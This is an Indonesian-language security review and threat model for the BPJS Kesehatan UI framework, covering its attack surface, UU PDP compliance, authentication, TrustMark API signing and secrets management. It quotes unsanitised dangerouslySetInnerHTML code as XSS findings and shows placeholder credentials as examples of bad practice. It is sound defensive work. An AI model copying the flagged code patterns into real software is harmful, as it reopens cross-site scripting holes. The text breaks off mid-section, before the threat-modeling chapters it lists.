# DOKUMEN TINJAUAN ARSITEKTUR SISTEM, ALUR DATA, KEAMANAN, DAN PEMODELAN ANCAMAN (THREAT MODELING)
## SISTEM DESIGN SYSTEM & WEB APPLICATION FRAMEWORK BPJS KESEHATAN

---

**Nomor Dokumen:** BPJS-TI-SEC-REV-2026-001  
**Klasifikasi Dokumen:** RAHASIA / INTERNAL TERBATAS  
**Versi Dokumen:** 1.0.0  
**Tanggal Rilis:** 8 Oktober 2026  
**Penyusun:** Tim Arsitektur & Keamanan Siber Framework UI/UX BPJS Kesehatan  
**Status Evaluasi:** Formal Security Assessment & Architecture Review  

---

## DAFTAR ISI

1. [BAB 1: RINGKASAN EKSEKUTIF & RUANG LINGKUP PENILAIAN KEAMANAN](#bab-1-ringkasan-eksekutif--ruang-lingkup-penilaian-keamanan)
2. [BAB 2: TINJAUAN ARSITEKTUR SISTEM & PEMETAAN PERMUKAAN SERANGAN (ATTACK SURFACE)](#bab-2-tinjauan-arsitektur-sistem--pemetaan-permukaan-serangan-attack-surface)
3. [BAB 3: ANALISIS ALUR DATA & KEPATUHAN PERLINDUNGAN DATA PRIBADI (UU PDP NO. 27/2022)](#bab-3-analisis-alur-data--kepatuhan-perlindungan-data-pribadi-uu-pdp-no-272022)
4. [BAB 4: TINJAUAN OTENTIKASI (AUTHENTICATION), OTORISASI (AUTHORIZATION), & MANAJEMEN SESI](#bab-4-tinjauan-otentikasi-authentication-otorisasi-authorization--manajemen-sesi)
5. [BAB 5: TINJAUAN INTEGRASI SISTEM & KEAMANAN API (STANDAR BPJS TRUSTMARK)](#bab-5-tinjauan-integrasi-sistem--keamanan-api-standar-bpjs-trustmark)
6. [BAB 6: TINJAUAN PENGELOLAAN SECRETS & KUNCI KRIPTOGRAFI](#bab-6-tinjauan-pengelolaan-secrets--kunci-kriptografi)
7. [BAB 7: PEMODELAN ANCAMAN (THREAT MODELING) BERBASIS STRIDE & OWASP TOP 10](#bab-7-pemodelan-ancaman-threat-modeling-berbasis-stride--owasp-top-10)
8. [BAB 8: REKOMENDASI REMIDIASI BERTAHAP & PANDUAN IMPLEMENTASI TEKNIS (ACTIONABLE ROADMAP)](#bab-8-rekomendasi-remidiasi-bertahap--panduan-implementasi-teknis-actionable-roadmap)
9. [BAB 9: KESIMPULAN & LEMBAR PENGESAHAN](#bab-9-kesimpulan--lembar-pengesahan)

---

## BAB 1: RINGKASAN EKSEKUTIF & RUANG LINGKUP PENILAIAN KEAMANAN

### 1.1 Latar Belakang & Tujuan
Badan Penyelenggara Jaminan Sosial (BPJS) Kesehatan mengoperasikan ekosistem digital berskala nasional yang melayani lebih dari 260 juta jiwa penduduk Indonesia dan terhubung ke puluhan ribu Fasilitas Kesehatan Tingkat Pertama (FKTP) serta Fasilitas Kesehatan Rujukan Tingkat Lanjutan (FKRTL). 

Proyek **UIUX_Framework** dibangun sebagai fondasi standarisasi antarmuka digital terpadu yang memadukan:
1. **Core Design System (BEM CSS):** Modul visual baku, ber-prefiks `bpjs-*`, independen dari kerangka kerja JavaScript (*framework-agnostic*), dan patuh aksesibilitas WCAG 2.1 Level AA.
2. **Next.js 14 Web Portal & Documentation:** Portal referensi komponen, katalog interaktif, pedoman perancangan UI/UX, dan pustaka mikrokopi resmi.
3. **BPJS Visual Studio (Puck Engine):** Visual page builder berkemampuan seret-dan-lepas (*drag-and-drop*) yang mendukung 46 komponen modular dan 15 kerangka halaman (*skeleton templates*).

Mengingat peran strategis framework ini sebagai pondasi pembuatan portal-portal aplikasi BPJS Kesehatan di masa mendatang, tinjauan arsitektur komprehensif, evaluasi kepatuhan hukum data, audit alur data, dan pemodelan ancaman (*threat modeling*) mutlak diperlukan guna mengidentifikasi kerentanan sejak tahap perancangan (*Security by Design*).

### 1.2 Ruang Lingkup Sistem (Scope of Assessment)
Audit arsitektur dan evaluasi keamanan ini mencakup:
* **Komponen In-Scope:**
  * Seluruh kode sumber aplikasi frontend portal Next.js 14 (`apps/web`).
  * Mesin perancang visual visual builder Puck (`apps/web/lib/puck/` dan `apps/web/components/puck/`).
  * Pustaka Core Design System CSS & SCSS (`packages/design-system` dan `apps/web/public/bpjs.css`).
  * 15 berkas template HTML statis resmi (`apps/web/public/bpjs-templates/` dan `design-system/src/templates/`).
  * Model alur data, skema relasi basis data PostgreSQL, dan rancangan spesifikasi RESTful API.
  * Mekanisme pertukaran data peserta JKN, verifikasi klaim kesehatan, serta integrasi BPJS TrustMark.
* **Komponen Out-of-Scope:**
  * Pengujian penetrasi fisik (*physical penetration test*) pada data center BPJS Kesehatan.
  * Audit infrastruktur cloud provider Vercel pada level hypervisor.

### 1.3 Metodologi Evaluasi
Penilaian ini menggabungkan beberapa metodologi terstandarisasi industri:
1. **STRIDE Threat Modeling (Microsoft):** Pengelompokan potensi serangan ke dalam kategori *Spoofing*, *Tampering*, *Repudiation*, *Information Disclosure*, *Denial of Service*, dan *Elevation of Privilege*.
2. **OWASP Top 10 Web Application Security Risks (2021):** Pemeriksaan terhadap 10 kategori risiko keamanan aplikasi web teratas.
3. **Kepatuhan Regulasi UU PDP (UU No. 27 Tahun 2022):** Analisis tata kelola dan perlindungan Data Pribadi Umum (NIK, No Kartu JKN) serta Data Pribadi Spesifik (Rekam Medis, Diagnosa ICD-10).
4. **Standar Keamanan Integrasi BPJS TrustMark:** Evaluasi otentikasi header `X-Cons-ID`, `X-Timestamp`, `X-Signature` (HMAC-SHA256), dan enkripsi payload AES-256-CBC.

### 1.4 Postur Keamanan & Matriks Skor Risiko Global
Berdasarkan hasil audit mendalam terhadap basis kode dan arsitektur, berikut adalah ringkasan postur risiko awal:

| Dimensi Penilaian | Status Saat Ini | Skor Risiko Awal | Catatan Utama |
| :--- | :---: | :---: | :--- |
| **Arsitektur & Attack Surface** | Cukup Terisolasi | **SEDANG** | Ketiadaan HTTP Security Headers baku; keberadaan *dangerouslySetInnerHTML* tanpa sanitasi DOMPurify. |
| **Alur Data & UU PDP** | Belum Terproteksi | **TINGGI** | Belum ada mekanisme masking dinamis untuk NIK & No. JKN di antarmuka; data layout disimpan mentah di LocalStorage. |
| **AuthN & AuthZ** | Belum Terintegrasi | **TINGGI** | Portal Next.js belum memiliki middleware proteksi rute; endpoint `/builder` dapat diakses tanpa autentikasi SSO BPJS. |
| **Integrasi & API (TrustMark)** | Desain Konseptual | **SEDANG** | Memerlukan implementasi Backend-For-Frontend (BFF) agar kredensial Consumer ID/Secret tidak terekspos ke browser. |
| **Pengelolaan Secrets** | Aman di Git | **RENDAH** | Tidak ditemukan kebocoran kredensial hardcoded pada git commit, namun kebijakan rotasi rahasia belum didefinisikan. |
| **Injeksi & Manipulasi DOM** | Rentan Reflected XSS | **TINGGI** | Rendering kode HTML langsung via React dangerouslySetInnerHTML pada katalog komponen dan preview editor. |

---

## BAB 2: TINJAUAN ARSITEKTUR SISTEM & PEMETAAN PERMUKAAN SERANGAN (ATTACK SURFACE)

### 2.1 Topologi Arsitektur Eksisting
Arsitektur repositori UIUX_Framework berbasis **Turborepo Monorepo** dengan manajer paket pnpm, yang terdiri atas beberapa lapisan:

```
+-----------------------------------------------------------------------------------+
|                                 PENGGUNA / BROWSER                                |
|  - Pegawai BPJS (Internal)     - Faskes FKTP / FKRTL     - Pengembang Web / Vendor|
+-----------------------------------------------------------------------------------+
                                         |
                                  HTTPS (TLS 1.3)
                                         v
+-----------------------------------------------------------------------------------+
|                        EDGE / REVERSE PROXY LAYER (Vercel / Nginx)                |
|  - Routing I18n (/en, /id)     - Caching Aset Statis      - DNS & SSL Termination |
+-----------------------------------------------------------------------------------+
                                         |
                                         v
+-----------------------------------------------------------------------------------+
|                      APLIKASI WEB NEXT.JS 14 (App Router)                         |
|  - apps/web/app/[locale]/page.tsx (Showcase & Dokumentasi)                        |
|  - apps/web/app/[locale]/builder/page.tsx (BPJS Visual Studio / Puck Canvas)      |
|  - apps/web/app/[locale]/catalog/page.tsx (Katalog 46 Komponen BEM)               |
|  - apps/web/middleware.ts (Locale Rewriting)                                      |
+-----------------------------------------------------------------------------------+
             |                                              |
             v                                              v
+----------------------------+             +----------------------------------------+
| CORE DESIGN SYSTEM CSS     |             | CLIENT PERSISTENCE LAYER               |
| - public/bpjs.css (22.6 KB)|             | - Browser LocalStorage:                |
| - 46 BEM Components        |             |   * "bpjs-puck-studio-data-v1"         |
| - 15 Skeleton Templates    |             |   * "bpjs-canvas-layout-v1"            |
+----------------------------+             +----------------------------------------+
                                                    |
                                                    v
+-----------------------------------------------------------------------------------+
|                     BACKEND SERVICES & DATABASE (Target Arsitektur)               |
|  - Next.js API Routes / API Gateway BPJS (/api/v1/*)                              |
|  - PostgreSQL 16 (12 Tabel 3NF: users, peserta_jkn, klaim_layanan, dll.)           |
|  - BPJS TrustMark & Web Services (VClaim, P-Care, Mobile JKN, Antrean Faskes)     |
+-----------------------------------------------------------------------------------+
```

### 2.2 Batas Kepercayaan Sistem (Trust Boundaries)
Dalam arsitektur saat ini, terdapat 4 batas kepercayaan utama (*Trust Boundaries*):
1. **TB-1: Batas antara Browser Klien dan Server Next.js:**  
   Segala masukan dari pengguna (input teks, query filter, parameter rute, berkas JSON konfigurasi builder) berasal dari domain *untrusted*.
2. **TB-2: Batas antara Canvas Puck Visual Builder dan DOM Browser:**  
   Puck mengizinkan penyusunan pohon komponen visual dalam bentuk data JSON dan merender sampel kode HTML mentah ke layar.
3. **TB-3: Batas antara Portal Next.js dan Basis Data Internal (PostgreSQL):**  
   Akses data harus dikendalikan melalui lapisan abstraksi kueri terenkripsi dan terhindar dari kueri dinamis yang tidak disanitasi.
4. **TB-4: Batas antara Portal Framework dan Web Service Eksternal BPJS (TrustMark/VClaim):**  
   Pertukaran data melintasi jaringan publik/VPN yang wajib diproteksi menggunakan HMAC-SHA256 signature dan enkripsi simetris AES-256.

### 2.3 Dekonstruksi Permukaan Serangan (Attack Surface Decomposition)

#### A. Client-Side Web Surface
* **Komponen Puck Visual Builder (`/builder`):**  
  Pengguna dapat memuat template JSON, memodifikasi prop teks, warna, atribut aksi, dan menyimpan kembali ke browser. Jika payload JSON diimpor dari berkas luar yang dirancang khusus oleh penyerang (*malicious JSON export*), struktur tersebut dapat memicu eksekusi kode berbahaya.
* **Komponen Catalog & Preview Editor:**  
  Terdapat mekanisme rendering markup HTML langsung pada komponen:
  * `apps/web/components/page-builder/preview-component.tsx` (Baris 400–403):
    ```tsx
    <div
      className="w-full py-4 overflow-x-auto"
      dangerouslySetInnerHTML={{
        __html: codeContent || currentBpjsComp?.htmlSample || `<button type="button" class="bpjs-button">${displayName}</button>`,
      }}
    />
    ```
  * `apps/web/components/bpjs/bpjs-components-catalog.tsx` (Baris 604–606):
    ```tsx
    <div
      className="w-full"
      dangerouslySetInnerHTML={{ __html: selectedComp.htmlSample }}
    />
    ```
  * **Analisis Risiko:** Properti `dangerouslySetInnerHTML` merender markup mentah tanpa melalui pembersihan (*sanitization*) `DOMPurify`. Jika `codeContent` atau data sampel komponen dapat dimanipulasi melalui URL parameter, input pengguna, atau state eksternal, penyerang dapat menyuntikkan skrip Cross-Site Scripting (XSS).
* **Inline Script Handlers pada Template HTML Statis:**  
  Ditemukan atribut `onclick="alert(...)"` pada berkas:
  * `apps/web/public/bpjs-templates/data-list-filter.html` (Baris 66–67).
  * `apps/web/public/docs/index.html` (Baris 381, 387, 401, dst. pada fungsi `copyCode(this)`).
  * `design-system/src/templates/data-list-filter.html` (Baris 66–67).
  * **Analisis Risiko:** Keberadaan atribut event inline (`onclick`) mengharuskan konfigurasi Content Security Policy (CSP) mengaktifkan opsi `'unsafe-inline'`. Hal ini melemahkan pertahanan browser secara fundamental terhadap serangan XSS.

#### B. Server-Side & Middleware Surface
* **File `apps/web/middleware.ts`:**  
  Kode saat ini hanya memeriksa segment bahasa (`/en`, `/id`) dan melakukan rewrite URL:
  ```typescript
  export function middleware(request: NextRequest) {
    const pathname = request.nextUrl.pathname;
    const pathnameHasLocale = locales.some(...);
    if (pathnameHasLocale) return NextResponse.next();
    ...
  }
  ```
  * **Analisis Risiko:** Middleware tidak melakukan verifikasi token sesi, otentikasi peran (RBAC), pemeriksaan IP whitelisting, maupun injeksi HTTP Security Headers. Semua rute internal dapat diakses secara publik tanpa batas.
* **File `apps/web/next.config.ts`:**  
  Konfigurasi Next.js tidak memiliki fungsi `headers()` yang mendefinisikan proteksi HTTP standar industri:
  * `Content-Security-Policy (CSP)`: **TIDAK ADA**
  * `X-Frame-Options: DENY / SAMEORIGIN`: **TIDAK ADA** (Rentan terhadap serangan Clickjacking pada visual builder).
  * `X-Content-Type-Options: nosniff`: **TIDAK ADA** (Rentan terhadap MIME-sniffing attacks).
  * `Strict-Transport-Security (HSTS)`: **TIDAK ADA** (Rentan terhadap downgrade serangan HTTP man-in-the-middle).
  * `Referrer-Policy: strict-origin-when-cross-origin`: **TIDAK ADA**.
  * `Permissions-Policy`: **TIDAK ADA** (Akses ke mikrofon, kamera, geolokasi tidak dibatasi).

#### C. Client Storage Persistence Surface
* Ditemukan penyimpanan layout state visual builder langsung ke `window.localStorage`:
  * Kunci: `bpjs-puck-studio-data-v1` di `apps/web/components/puck/puck-studio-editor.tsx`.
  * Kunci: `bpjs-canvas-layout-v1` di `apps/web/lib/store/layout-store.ts`.
  * **Analisis Risiko:** `localStorage` dapat diakses oleh skrip JavaScript apa pun yang berjalan pada domain yang sama. Apabila terjadi celah XSS, seluruh draf rancangan formulir klaim atau data mockup yang tersimpan dapat diekfiltrasi atau dimanipulasi tanpa deteksi.

---

## BAB 3: ANALISIS ALUR DATA & KEPATUHAN PERLINDUNGAN DATA PRIBADI (UU PDP NO. 27/2022)

### 3.1 Diagram Alur Data Sistem (Data Flow Diagram - DFD)

#### Alur Data Level 0 (Context Diagram)
```
+------------------+                    +------------------------------------+                    +---------------------+
|                  | --- Kredensial --->|                                    |<--- Status Klaim --|  Web Services BPJS  |
|   Pengguna /     | <-- Sesi & Token --|                                    |--- Enkripsi Data ->| (VClaim / TrustMark)|
| Petugas Faskes   | --- Filter/Klaim ->|        PORTAL UIUX FRAMEWORK       |                    +---------------------+
|                  | <-- Data Masking --|            BPJS KESEHATAN          |
+------------------+                    +------------------------------------+
                                                        |      ^
                                              Tulis Log |      | Baca Data
                                                        v      |
                                        +------------------------------------+
                                        |  Basis Data Internal PostgreSQL 16 |
                                        | (users, peserta_jkn, klaim, audit) |
                                        +------------------------------------+
```

#### Alur Data Level 1 (Proses Verifikasi Klaim & Visual Layout)
1. **D-1 (Input Pengguna):** Petugas memasukkan Nomor Kartu JKN atau NIK pada form antarmuka Template 4 (`data-list-filter.html`) atau Template 9 (`upload-file.html`).
2. **D-2 (Validasi Klien):** Komponen input memvalidasi format string (13 digit angka untuk JKN, 16 digit angka untuk NIK).
3. **D-3 (Pengiriman Aman):** Data dikirim melalui HTTPS POST/GET dengan header otorisasi Bearer JWT.
4. **D-4 (Pemeriksaan Hak Akses):** Middleware / API Route memverifikasi apakah role pengguna berhak membaca peserta dari kode faskes terkait.
5. **D-5 (Kueri Basis Data):** Service memanggil tabel `peserta_jkn` menggunakan parameterized query untuk mencegah SQL Injection.
6. **D-6 (Transformasi & Masking):** Nilai NIK dan Nomor Kartu dimasking di sisi server sebelum dikembalikan ke klien (misalnya: `317101******0005`).
7. **D-7 (Pencatatan Audit Trail):** Transaksi dicatat secara append-only ke tabel `system_audit_logs` meliputi: User ID, Timestamp, IP Address, Action ("READ_PESERTA"), Resource ID.

### 3.2 Klasifikasi Inventaris Data (Data Inventory & Classification)
Sesuai amanat Undang-Undang Republik Indonesia Nomor 27 Tahun 2022 tentang Perlindungan Data Pribadi (UU PDP), data yang dikelola dalam ekosistem ini diklasifikasikan menjadi 3 tingkatan:

| Kategori Data | Contoh Entitas Data | Tingkat Sensitivitas | Kewajiban Regulasi UU PDP |
| :--- | :--- | :---: | :--- |
| **Data Pribadi Spesifik** (Pasal 4 Ayat 2 UU PDP) | Data Kesehatan, Riwayat Diagnosa (ICD-10), Dokumen Resume Medis, Berkas Surat Elegibilitas Peserta (SEP). | **SANGAT TINGGI (CRITICAL)** | Enkripsi wajib pada saat transit (TLS 1.3) dan saat diam (AES-256). Akses berbasis *need-to-know* ketat, audit log lengkap. |
| **Data Pribadi Umum** (Pasal 4 Ayat 3 UU PDP) | NIK (16 digit), Nomor Kartu JKN (13 digit), Nama Lengkap, Tanggal Lahir, Jenis Kelamin, Alamat Domisili, Nomor Telepon. | **TINGGI (CONFIDENTIAL)** | Wajib dimasking pada tampilan UI publik/operasional. Dilarang diekspos melalui URL query string atau log tak terenkripsi. |
| **Data Operasional & Metadata Desain** | Konfigurasi Layout Puck (JSON), Skema Warna CSS, Preferensi Tema (Light/Dark), Log Akses Navigasi. | **RENDAH (INTERNAL)** | Integritas data dijaga dari modifikasi ilegal (*tampering*). Bebas dari kewajiban sanksi UU PDP. |

### 3.3 Matriks Kepatuhan Prinsip UU PDP No. 27/2022

| Prinsip UU PDP | Implementasi pada UIUX_Framework | Status Kepatuhan | Tindakan Remediasi yang Diperlukan |
| :--- | :--- | :---: | :--- |
| **Tujuan Terbatas & Spesifik (Pasal 16 Ayat 1)** | Pengambilan data peserta hanya untuk verifikasi kepesertaan dan pengajuan klaim pelayanan. | **PATUH** | Menjaga konsistensi batasan scope API endpoint. |
| **Minimisasi Data (Pasal 16 Ayat 2)** | Antarmuka tabel hanya menampilkan informasi yang dibutuhkan operator faskes. | **SEBAGIAN** | Halaman detail peserta tidak boleh merender riwayat keluarga lengkap jika tidak relevan dengan klaim aktif. |
| **Keamanan Pemrosesan Data (Pasal 35)** | Mengamankan data pribadi dari akses tanpa hak dan kebocoran. | **BELUM LENGKAP** | Wajib menerapkan enkripsi tingkat kolom (*field-level encryption*) untuk kolom `nik` dan `diagnosa_icd10` di PostgreSQL. |
| **Kerahasiaan Data (Data Masking)** | Tampilan NIK dan No Kartu pada antarmuka web. | **BELUM PATUH** | Template statis saat ini menampilkan nomor kartu secara penuh (`JKN-005678`). Wajib diterapkan masking otomatis. |
| **Hak Subjek Data (Pasal 5-13)** | Hak perbaikan data (*rectification*) dan hak akses riwayat klaim. | **TERDESAIN** | API `POST /api/v1/participants` telah mengakomodasi mutasi dan koreksi data melalui validasi data resmi Dukcapil. |

---

## BAB 4: TINJAUAN OTENTIKASI (AUTHENTICATION), OTORISASI (AUTHORIZATION), & MANAJEMEN SESI

### 4.1 Status Otentikasi Saat Ini pada Codebase
Saat ini, proyek `UIUX_Framework` difokuskan pada demonstrasi modul antarmuka dan editor halaman visual. Audit terhadap codebase menunjukkan:
1. **Tidak Ada Modul Autentikasi Aktif:** Rute `/builder`, `/catalog`, dan `/docs` dapat diakses langsung secara anonim.
2. **Ketiadaan Session Token Verifier:** `apps/web/middleware.ts` tidak membaca cookie sesi atau header otentikasi.
3. **Template Formulir Otentikasi Masih Statis:** Berkas `apps/web/public/bpjs-templates/login.html` dan `lupa-password.html` menyajikan elemen UI form murni tanpa integrasi endpoint backend yang aman.

### 4.2 Desain Arsitektur Otentikasi Target (SSO BPJS Kesehatan)
Untuk implementasi produksi enterprise BPJS Kesehatan, arsitektur otentikasi wajib menggunakan standar **OpenID Connect (OIDC)** dan **OAuth 2.0 dengan PKCE (Proof Key for Code Exchange)** yang terintegrasi dengan Identity Provider (IdP) terpusat BPJS:

```
+----------+          1. Akses Rute Dilindungi          +----------------------+
|          | -----------------------------------------> |                      |
|          | <------- 2. Redirect ke SSO BPJS --------  |  Portal Web Next.js  |
|  Browser |                                            |  (Client App / BFF)  |
|  Klien   |          3. Autentikasi Kredensial         +----------------------+
|          | -----------------------------------------> |                      |
|          | <------- 4. Auth Code + PKCE Challenge --- |  IdP SSO BPJS        |
|          |                                            |  (Keycloak / Ping)   |
|          |          5. Pertukaran Auth Code & PKCE    +----------------------+
|          | -----------------------------------------> |                      |
|          | <------- 6. Issue ID Token & Refresh Token |  OAuth 2.0 Token Svc |
+----------+                                            +----------------------+
```

#### Spesifikasi Mekanisme Keamanan Otentikasi:
1. **Multi-Factor Authentication (MFA):**  
   Wajib diterapkan bagi akun pengguna berkategori Pegawai Internal (Verifikator Cabang, Superadmin) menggunakan Time-based One-Time Password (TOTP via Google Authenticator atau aplikasi internal BPJS) atau FIDO2/WebAuthn hardware key.
2. **Perlindungan Terhadap Brute Force & Credential Stuffing:**  
   * Pembatasan percobaan login maksimal 5 kali berturut-turut per alamat IP dan per akun dalam rentang waktu 15 menit (*Account Lockout Policy*).
   * Penerapan CAPTCHA (Cloudflare Turnstile atau reCAPTCHA Enterprise) setelah 3 kali percobaan gagal.
   * Pencatatan log kegagalan login secara real-time ke Security Information and Event Management (SIEM).

### 4.3 Manajemen Sesi & Keamanan Token

#### A. Kebijakan Token JWT:
* **Access Token:** Umur masa berlaku pendek (*short-lived*), maksimum **15 menit**. Mengandung klaim identitas minimum: `sub` (User ID), `nip`, `role`, `kode_faskes`, `exp`.
* **Refresh Token:** Umur masa berlaku **8 jam** (sesuai jam operasional kerja). Wajib menerapkan mekanisme **Refresh Token Rotation (RTR)**: setiap kali refresh token digunakan untuk mendapatkan access token baru, refresh token lama otomatis dibatalkan (*revoked*), dan refresh token baru diterbitkan.

#### B. Penyimpanan Sesi yang Aman (Anti-XSS Storage Pattern):
* **LARANGAN KERAS:** Menyimpan JWT Access Token atau Refresh Token di dalam `localStorage` atau `sessionStorage`. Jika skrip XSS berhasil dieksekusi, token dapat dicuri secara instan.
* **STANDAR BAKU:** Token wajib disimpan di dalam **HTTP-only Cookie** dengan atribut pertahanan:
  ```http
  Set-Cookie: bpjs_session_token=eyJhbGciOi...; 
              Path=/; 
              Secure; 
              HttpOnly; 
              SameSite=Strict; 
              Max-Age=900; 
              Domain=.bpjs-kesehatan.go.id
  ```
  * `HttpOnly`: Mencegah pembacaan cookie oleh skrip JavaScript klien (`document.cookie`).
  * `Secure`: Menjamin transmisi cookie hanya melalui jalur terenkripsi HTTPS.
  * `SameSite=Strict`: Menangkal serangan Cross-Site Request Forgery (CSRF) dari domain luar.

### 4.4 Model Otorisasi: Kombinasi RBAC dan ABAC
Aplikasi harus menerapkan otorisasi berlapis (*Defense in Depth*) yang menggabungkan:

#### 1. Role-Based Access Control (RBAC)
Penetapan peran standar pada tabel basis data `roles`:
* `SUPER_ADMIN`: Akses penuh konfigurasi sistem, audit log global, dan manajemen template builder.
* `VERIFIKATOR_KANTOR_CABANG`: Menyetujui atau menolak berkas klaim pelayanan kesehatan, mengunduh berkas resume medis.
* `OPERATOR_FASKES_PRIMER`: Memasukkan data peserta baru, melakukan mutasi FKTP, melihat status tagihan faskes miliknya.
* `PESERTA_JKN_PUBLIK`: Hanya dapat melihat profil pribadi dan status kepesertaan sendiri.

#### 2. Attribute-Based Access Control (ABAC / Multi-Tenancy Isolation)
Peran `OPERATOR_FASKES_PRIMER` tidak boleh melihat data klaim dari faskes lain. Akses kueri harus selalu mengunci atribut kontekstual:
$$\text{Izin Akses} \iff (\text{Role} \in \{\text{OPERATOR\_FASKES}\}) \land (\text{User.kode\_faskes} == \text{Resource.kode\_faskes})$$
Kegagalan validasi ABAC ini merupakan celah Broken Object Level Authorization (BOLA / IDOR) yang sangat berbahaya pada sistem kesehatan.

---

## BAB 5: TINJAUAN INTEGRASI SISTEM & KEAMANAN API (STANDAR BPJS TRUSTMARK)

### 5.1 Protokol Keamanan Header BPJS TrustMark
Integrasi antarmuka BPJS Kesehatan (termasuk VClaim, P-Care, dan Antrean Online) mewajibkan kepatuhan terhadap standar **BPJS TrustMark Web Service**. Setiap permintaan HTTP ke endpoint backend BPJS wajib menyertakan 4 parameter verifikasi integritas:

```http
POST /api/v1/claims/submission HTTP/1.1
Host: api.bpjs-kesehatan.go.id
X-Cons-ID: 12345
X-Timestamp: 1728374400
X-Signature: kL8z0P7qW9...[Base64 HMAC-SHA256]
user_key: 8a9fbc12e45d...
Content-Type: application/json
Authorization: Bearer eyJhbGciOi...
```

#### Komponen & Rumus Kalkulasi Kriptografi:
1. **X-Cons-ID:** Identitas unik aplikasi/konsumen (Consumer ID) yang terdaftar di sistem BPJS Kesehatan.
2. **X-Timestamp:** Waktu standar UTC dalam satuan detik (*Unix Epoch Timestamp*). Toleransi perbedaan waktu (*clock drift window*) maksimum **± 5 menit (300 detik)** untuk mencegah serangan pemutaran ulang (*Replay Attacks*).
3. **X-Signature:** Nilai tanda tangan kriptografis yang dihasilkan dari algoritma HMAC-SHA256:
   $$\text{Signature Data} = \text{ConsID} + \text{"\&"} + \text{Timestamp}$$
   $$\text{HMAC Key} = \text{SecretKey}$$
   $$\text{X-Signature} = \text{Base64}\Big(\text{HMAC-SHA256}\big(\text{Signature Data}, \text{HMAC Key}\big)\Big)$$
4. **user_key:** Kunci unik spesifik modul yang diotorisasi oleh Kantor Pusat BPJS Kesehatan.

### 5.2 Mekanisme Enkripsi & Dekripsi Payload (AES-256-CBC + LZ-String)
Respons data sensitif dari endpoint BPJS tidak dikirim dalam format JSON terbuka, melainkan dienkripsi secara simetris guna menjamin kerahasiaan saat melintasi jaringan:

1. **Pembangkitan Kunci Enkripsi Turunan (Derived Key):**
   $$\text{Key String} = \text{ConsID} + \text{SecretKey} + \text{Timestamp}$$
   $$\text{Key Hash} = \text{SHA-256}(\text{Key String})$$
   * Ambil 32 byte pertama sebagai kunci AES-256 (`Key`).
   * Ambil 16 byte pertama dari `Key Hash` sebagai Initialization Vector (`IV`).
2. **Dekripsi Payload:**
   * Lakukan dekripsi ciphertext menggunakan algoritma **AES-256-CBC** dengan `Key` dan `IV`.
3. **Dekompresi Data:**
   * String hasil dekripsi didekompresi menggunakan pustaka **LZ-string** (`decompressFromEncodedURIComponent`) untuk menghasilkan JSON string murni.

### 5.3 Pola Integrasi Aman: Backend-For-Frontend (BFF) Pattern
Sangat penting untuk dicatat bahwa **Client Browser dilarang keras melakukan kalkulasi HMAC atau menyimpan Consumer Secret**.

```
[ BROWSER / KLIEN NEXT.JS ]
         |
         | 1. POST /api/v1/claims (Hanya membawa session cookie internal)
         v
[ NEXT.JS BFF / API ROUTE (SERVER-SIDE) ]
  * Mengambil CONS_ID & SECRET_KEY dari HashiCorp Vault / Lingkungan Aman
  * Membuat X-Timestamp & X-Signature (HMAC-SHA256)
  * Menginjeksi header X-Cons-ID, X-Signature, user_key
         |
         | 2. Proxy request terenkripsi ke Core API BPJS
         v
[ CORE BPJS WEB SERVICES (VClaim / TrustMark) ]
```
Pola Backend-For-Frontend menjamin kredensial rahasia tetap berada di dalam perimeter server yang terisolasi dan tidak pernah bocor ke jaringan publik pengguna.

### 5.4 Proteksi API: Rate Limiting, Validasi, & Kebijakan CORS
1. **Rate Limiting & Anti-DDoS:**  
   Penerapan algoritma *Token Bucket* berbasis in-memory Redis pada gateway API:
   * Endpoint Publik (Pencarian Katalog Komponen): Maksimal 60 request/menit per IP.
   * Endpoint Transaksional (Pencarian NIK & Klaim): Maksimal 15 request/menit per user session.
   * Endpoint Otentikasi (`/api/v1/auth/login`): Maksimal 5 request/menit per IP.
2. **Validasi Skema Input Ketat (Strict Schema Validation):**  
   Setiap payload permintaan masuk wajib divalidasi menggunakan pustaka seperti `Zod` di sisi server sebelum diproses:
   * Memeriksa panjang karakter, tipe data, dan regex (`/^[0-9]{16}$/` untuk NIK).
   * Menolak atribut yang tidak didefinisikan (*strip unknown keys*) guna mencegah kerentanan Mass Assignment.
3. **Konfigurasi CORS (Cross-Origin Resource Sharing):**  
   * **LARANGAN:** Header `Access-Control-Allow-Origin: *`.
   * **REKOMENDASI:** Whitelisting domain resmi internal BPJS secara eksplisit:
     ```http
     Access-Control-Allow-Origin: https://portal.bpjs-kesehatan.go.id
     Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS
     Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With
     Access-Control-Allow-Credentials: true
     ```

---

## BAB 6: TINJAUAN PENGELOLAAN SECRETS & KUNCI KRIPTOGRAFI

### 6.1 Audit Kredensial pada Basis Kode Saat Ini
Pemeriksaan menyeluruh terhadap riwayat commit git dan struktur direktori proyek menunjukkan:
* **Status Berkas Lingkungan (.env):** Tidak ditemukan berkas `.env`, `.env.local`, atau `.env.production` yang tidak sengaja ter-commit ke dalam repositori git (berkas telah tercakup dalam `.gitignore`).
* **Pencarian String Kredensial:** Tidak ditemukan string hardcoded berupa Private Key RSA, AWS Access Key, atau Consumer Secret BPJS di dalam file kode sumber JavaScript/TypeScript.

### 6.2 Bahaya Variabel Lingkungan Awalan `NEXT_PUBLIC_`
Dalam ekosistem Next.js, variabel lingkungan yang diawali dengan prefiks `NEXT_PUBLIC_` secara otomatis **di-inline dan dikompilasi ke dalam bundle JavaScript klien** saat tahap `next build`.
* **TEMUAN RISIKO POTENSIAL:** Jika seorang pengembang di masa depan mendefinisikan kunci rahasia BPJS seperti:
  ```env
  NEXT_PUBLIC_BPJS_CONS_ID=12345
  NEXT_PUBLIC_BPJS_SECRET_KEY=secret_kesehatan_xyz
  ```
  Maka seluruh kunci tersebut akan dapat dibaca secara transparan oleh siapapun melalui *View Source* atau DevTools browser.
* **KEBIJAKAN KETAT:**
  * Variabel rahasia (`DATABASE_URL`, `BPJS_SECRET_KEY`, `JWT_SIGNING_KEY`) **DILARANG MENGGUNAKAN** awalan `NEXT_PUBLIC_`.
  * Awalan `NEXT_PUBLIC_` hanya diperbolehkan untuk konfigurasi umum non-sensitif (misalnya: `NEXT_PUBLIC_APP_VERSION`, `NEXT_PUBLIC_DEFAULT_LOCALE`).

### 6.3 Siklus Hidup Secrets & Solusi Manajemen Terpusat (Enterprise Secret Store)
Untuk lingkungan produksi, penyimpanan secrets di dalam berkas `.env` flat file pada server lokal tidak lagi direkomendasikan karena rentan terhadap kebocoran melalui backup atau akses root tidak sah.

```
